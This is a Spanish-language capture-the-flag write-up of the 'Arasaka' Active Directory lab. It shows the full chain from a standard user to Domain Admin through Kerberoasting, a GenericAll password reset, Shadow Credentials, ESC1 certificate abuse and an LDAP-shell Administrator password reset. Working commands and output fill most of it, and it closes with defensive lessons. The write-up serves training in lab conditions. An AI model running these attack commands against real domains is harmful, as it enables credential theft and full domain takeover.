# Writeup: Arasaka (HackSmarter — Fácil)

Arasaka es una máquina **Fácil** de Active Directory sobre **Windows Server 2022** (`hacksmarter.local`) bajo un escenario de **assumed breach** con credenciales de un usuario estándar (`faraday`). La cadena encadena cuatro vectores: **Kerberoasting** de `alt.svc`, **GenericAll** de `alt.svc` sobre `Yorinobu`, **Shadow Credentials** de `Yorinobu` sobre `Soulkiller.svc`, y **ESC1** en la plantilla `AI_Takeover` para suplantar a `Administrator`. El `KDC_ERR_KEY_EXPIRED` al autenticar con el PFX se resuelve usando `certipy` en modo LDAP shell para resetear la contraseña del Administrador.

---

## Objetivo / Alcance

Eres miembro del Hack Smarter Red Team. Esta prueba de penetración opera bajo un escenario de brecha asumida, comenzando con credenciales válidas de un usuario de dominio estándar, `faraday`. El objetivo principal es simular un ataque realista, identificando y explotando vulnerabilidades para escalar privilegios de usuario estándar a Domain Administrator.

**Credenciales iniciales:** `faraday:hacksmarter123`

---

## Fase 1: Reconocimiento

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.0.31.150 -oG allPorts
nmap -sCV -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,49664,49668,55733,55734,55746,55760,55781,56277 10.0.31.150 -oN targeted
```

**Resultado (extracto):**

```
Domain: hacksmarter.local
Host: DC01; OS: Windows
Product_Version: 10.0.20348   ← Windows Server 2022
smb2-security-mode: Message signing enabled and required
Puertos relevantes: 88, 389, 445, 5985 (WinRM), 9389 (ADWS), 3389 (RDP)
```

**Observaciones clave:**

- DC `DC01.hacksmarter.local`, dominio `hacksmarter.local`.
- **WinRM (5985)** abierto → shell interactiva con credenciales válidas.
- **SMB signing requerido** → descartamos NTLM relay.

---

## Fase 2: Enumeración con `faraday`

```bash
nxc smb dc01.hacksmarter.local -u 'faraday' -p 'hacksmarter123' --shares
nxc smb dc01.hacksmarter.local -u 'faraday' -p 'hacksmarter123' --users
```

**Resultado (extracto):**

```
Shares: IPC$, NETLOGON, SYSVOL (solo lectura)
Usuarios: Administrator, krbtgt, Goro, alt.svc, Yorinobu, Hanako, Faraday,
          Smasher, Soulkiller.svc, Hellman, kei.svc, Silverhand.svc,
          Oda, the_emperor
```

**Hallazgo:** `faraday` no tiene permisos directos sobre shares ni grupos privilegiados. La enumeración pasa a BloodHound.

### 2.1 BloodHound

```bash
rusthound-ce -d hacksmarter.local -f dc01.hacksmarter.local -u 'faraday' -p 'hacksmarter123' --zip
bloodhound-start
```

**Hallazgos del grafo:**

- **`alt.svc` es Kerberoastable** (tiene SPN) y tiene **`GenericAll` sobre `Yorinobu`**.
- **`Yorinobu`** pertenece a **`Remote Desktop Users`** → acceso remoto al DC.
- **`Yorinobu`** tiene **`WRITE` sobre `Soulkiller.svc`** (descubierto en fases posteriores).
- **`Soulkiller.svc`** tiene derechos de enrolamiento sobre la plantilla **`AI_Takeover`** (ESC1).

---

## Fase 3: Kerberoasting → `alt.svc`

```bash
nxc ldap dc01.hacksmarter.local -u 'faraday' -p 'hacksmarter123' --kerberoasting output.txt
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt output.txt
```

**Resultado:**

```
alt.svc:babygirl1
```

```bash
nxc smb dc01.hacksmarter.local -u 'alt.svc' -p 'babygirl1' --shares
```

**Hallazgo:** credenciales válidas de `alt.svc` (`babygirl1`).

---

## Fase 4: `GenericAll` sobre `Yorinobu` → cambio de contraseña

`alt.svc` tiene `GenericAll` sobre `Yorinobu`, lo que permite resetear su contraseña:

```bash
bloodyad -d hacksmarter.local -u 'alt.svc' -p 'babygirl1' --host 10.0.31.150 get writable
bloodyad -d hacksmarter.local -u 'alt.svc' -p 'babygirl1' --host 10.0.31.150 set password Yorinobu 'P@ssword123!'
```

**Resultado (extracto):**

```
distinguishedName: CN=Yorinobu,CN=Users,DC=hacksmarter,DC=local
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE
[+] Password changed successfully!
```

**Hallazgo:** `Yorinobu` comprometido. Como pertenece a `Remote Desktop Users`, tiene acceso remoto. Verificamos WinRM:

```bash
nxc winrm dc01.hacksmarter.local -u 'yorinobu' -p 'P@ssword123!'
```

**Resultado:**

```
WINRM [+] hacksmarter.local\yorinobu:P@ssword123! (Pwn3d!)
```

---

## Fase 5: Shadow Credentials sobre `Soulkiller.svc`

Con `Yorinobu` autenticado, enumeramos sus permisos:

```bash
bloodyad -d hacksmarter.local -u yorinobu -p 'P@ssword123!' --host 10.0.31.150 get writable
```

**Resultado (extracto):**

```
distinguishedName: CN=Soulkiller.svc,CN=Users,DC=hacksmarter,DC=local
permission: WRITE
```

**Hallazgo:** `Yorinobu` tiene `WRITE` sobre `Soulkiller.svc`. Aplicamos **Shadow Credentials** para obtener su hash NT sin conocer su contraseña:

```bash
bloodyad -d hacksmarter.local -u yorinobu -p 'P@ssword123!' --host 10.0.31.150 add shadowCredentials soulkiller.svc
```

**Resultado:**

```
[+] KeyCredential generated with following sha256 of RSA key: c9e4b85f...
[+] TGT stored in ccache file Soulkiller.svc_w0.ccache
NT: f4ab68f27303bcb4024650d8fc5f973a
```

Verificamos el hash:

```bash
nxc smb dc01.hacksmarter.local -u 'soulkiller.svc' -H f4ab68f27303bcb4024650d8fc5f973a
```

**Resultado:**

```
SMB [+] hacksmarter.local\soulkiller.svc:f4ab68f27303bcb4024650d8fc5f973a
```

---

## Fase 6: ESC1 en la plantilla `AI_Takeover`

Enumeramos AD CS como `Soulkiller.svc` usando el ccache:

```bash
certipy-ad find -u soulkiller.svc -k -dc-ip 10.0.31.150 -target dc01.hacksmarter.local -vulnerable -stdout
```

**Resultado (extracto):**

```
Template Name: AI_Takeover
Enabled: True
Client Authentication: True
Enrollee Supplies Subject: True
Extended Key Usage: Client Authentication, Secure Email, EFS
Requires Manager Approval: False
Authorized Signatures Required: 0
Enrollment Rights: HACKSMARTER.LOCAL\Soulkiller.svc
[!] Vulnerabilities
  ESC1: Enrollee supplies subject and template allows client authentication.
```

**Hallazgo:** la plantilla **`AI_Takeover`** permite al solicitante especificar el Subject (SAN) y tiene EKU de Client Authentication. `Soulkiller.svc` puede enrolar. Esto es **ESC1** de manual: se puede solicitar un certificado con el UPN y SID de `Administrator`.

### 6.1 Solicitud del certificado

```bash
certipy-ad req -u soulkiller.svc -k -dc-ip 10.0.31.150 -target dc01.hacksmarter.local \
  -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' \
  -upn 'administrator@hacksmarter.local' \
  -sid 'S-1-5-21-3154413470-3340737026-2748725799-500'
```

**Resultado:**

```
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@hacksmarter.local'
[*] Certificate object SID is 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*] Saving certificate and private key to 'administrator.pfx'
```

**Hallazgo:** obtenemos `administrator.pfx` con el UPN y SID del Administrador.

---

## Fase 7: Autenticación como `Administrator`

### 7.1 Primer intento (falla por contraseña expirada)

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.31.150 -k
```

**Resultado:**

```
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_KEY_EXPIRED(Password has expired; change password to reset)
```

**Análisis:** la contraseña del Administrador ha expirado. `certipy auth` no puede obtener un TGT directamente, pero el certificado sigue siendo válido para autenticación LDAP.

### 7.2 Cambio de contraseña vía LDAP shell

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.31.150 -k -ldap-shell
```

**Resultado (extracto):**

```
[*] Authenticated to '10.0.31.150' as: 'u:HACKSMARTER\\Administrator'
# change_password Administrator 'NewP@ssword123!'
Attempting to set new password of: NewP@ssword123!
Password changed successfully
```

**Hallazgo:** `certipy` en modo `-ldap-shell` autentica vía LDAPS usando el certificado (sin necesidad de TGT) y permite resetear la contraseña del Administrador.

---

## Fase 8: Acceso como `Administrator` y flag final

```bash
evil-winrm -u 'Administrator' -p 'NewP@ssword123!' -i hacksmarter.local
```

**Resultado (extracto):**

```
*Evil-WinRM* PS C:\Users\Administrator> tree /f
C:.
+---Desktop
¦       root.txt
```

**Hallazgo:** acceso como **`Administrator`** y lectura de la flag final en `C:\Users\Administrator\Desktop\root.txt`.

---

## 📌 Conclusión

1. **Reconocimiento** → DC WS2022, dominio `hacksmarter.local`, WinRM abierto.
2. **Enumeración con `faraday`** → sin permisos directos; BloodHound revela `alt.svc` Kerberoastable y `GenericAll` sobre `Yorinobu`.
3. **Kerberoasting** → `alt.svc:babygirl1`.
4. **GenericAll sobre `Yorinobu`** → cambio de contraseña → WinRM como `Yorinobu`.
5. **WRITE sobre `Soulkiller.svc`** → Shadow Credentials → hash NT.
6. **ESC1 en `AI_Takeover`** → certificado con UPN/SID de `Administrator`.
7. **`KDC_ERR_KEY_EXPIRED`** → `certipy -ldap-shell` → reset de la contraseña del Administrador.
8. **WinRM como `Administrator`** → `root.txt`.

---

## 📚 Lecciones aprendidas

1. **Kerberoasting sigue siendo rentable**  
   `alt.svc` tenía una contraseña débil (`babygirl1`). Usar contraseñas largas y aleatorias en cuentas de servicio, o migrar a gMSA.

2. **`GenericAll` sobre un usuario permite resetear su contraseña**  
   Auditar permisos de escritura sobre objetos de usuario. `alt.svc` no debía tener `GenericAll` sobre `Yorinobu`.

3. **Shadow Credentials es una alternativa sigilosa a Kerberoasting/RBCD**  
   `WRITE` sobre `msDS-KeyCredentialLink` permite obtener el hash NT de la cuenta sin conocer su contraseña. Auditar permisos sobre este atributo.

4. **ESC1 en plantillas de AD CS es RCE como cualquier usuario del dominio**  
   La plantilla `AI_Takeover` permitía especificar el SAN y tenía EKU de Client Authentication. Un `Enrollee Supplies Subject: True` sin validación es crítico. Restringir las plantillas que permiten SAN arbitrario.

5. **El `KDC_ERR_KEY_EXPIRED` no bloquea ESC1**  
   Aunque la contraseña del Administrador esté expirada, el certificado sigue siendo válido para autenticación LDAP. `certipy -ldap-shell` permite resetear la contraseña sin TGT.
